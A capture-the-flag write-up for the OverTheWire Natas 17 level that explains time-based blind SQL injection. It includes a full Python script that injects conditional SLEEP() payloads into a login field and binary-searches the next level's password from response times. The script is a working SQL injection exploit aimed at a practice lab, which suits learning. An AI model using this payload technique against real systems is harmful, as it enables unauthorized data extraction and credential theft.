# Natas 17 → Level 18

## Level Task
Find the Natas 18 password. The login form's SQL query appears to execute with a time delay under certain conditions.

## My Understanding
This is a time-based blind SQL injection. Since there's no visible difference in the response content (unlike the boolean-based oracle in Natas 15), the vulnerability instead lets us inject a conditional `SLEEP()` call — if the condition is true, the response takes noticeably longer. Measuring response time per character lets us recover the password the same way as before, just using timing instead of text content as the oracle.

## Solution
```python
import requests

url = "http://natas17.natas.labs.overthewire.org/index.php"
auth = ("natas17", "[CURRENT-LEVEL_PASSWORD]")
charset = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
min_ord = min(ord(c) for c in charset)
max_ord = max(ord(c) for c in charset)

password = ""
delay = 2
threshold = 1.5

with requests.Session() as session:
    for pos in range(1, 33):
        low, high = min_ord, max_ord
        while low < high:
            mid = (low + high) // 2
            payload = (
                f'natas18" AND IF(ORD(SUBSTRING(password, {pos}, 1)) > {mid}, '
                f'SLEEP({delay}), 0) -- '
            )
            resp = session.post(
                url, data={"username": payload}, auth=auth, timeout=10
            )

            if resp.elapsed.total_seconds() >= threshold:
                low = mid + 1
            else:
                high = mid

        password += chr(low)
        print(f"Position {pos:2d}: {chr(low)} | Current: {password}")

print("Final password:", password)
```

## Command Breakdown
- `url`, `auth`, `charset`, `min_ord`, `max_ord` — same setup pattern as the Natas 15 script: endpoint, credentials, candidate character range for binary search.
- `delay = 2` — the number of seconds `SLEEP()` will pause if the injected condition is true.
- `threshold = 1.5` — the response-time cutoff used to decide whether the delay actually fired.
- `with requests.Session() as session:` — opens a persistent session for all requests.
- `for pos in range(1, 33):` — iterates over each character position in the password.
- `low, high = min_ord, max_ord` / `while low < high:` / `mid = (low + high) // 2` — standard binary search over the character's ASCII value.
- `payload = (...)` — builds a SQLi payload with `IF(condition, SLEEP(delay), 0)`, so the server only sleeps if the character's ASCII value exceeds `mid`.
- `resp = session.post(...)` — sends the payload, using a timeout so a hung request doesn't block forever.
- `if resp.elapsed.total_seconds() >= threshold:` — treats a slow response as "condition was true."
- `low = mid + 1` / `high = mid` — narrows the search range based on the timing result.
- `password += chr(low)` — records the recovered character once the binary search converges.
- `print(...)` — logs progress and final result.

## Key Takeaways
- Even with zero visible difference in page content, timing side-channels can leak data via blind SQL injection.
- `SLEEP()` inside a conditional is the classic tool for time-based blind SQLi.
- Setting a sensible timeout and threshold is important so a single slow/fast request doesn't distort the whole extraction.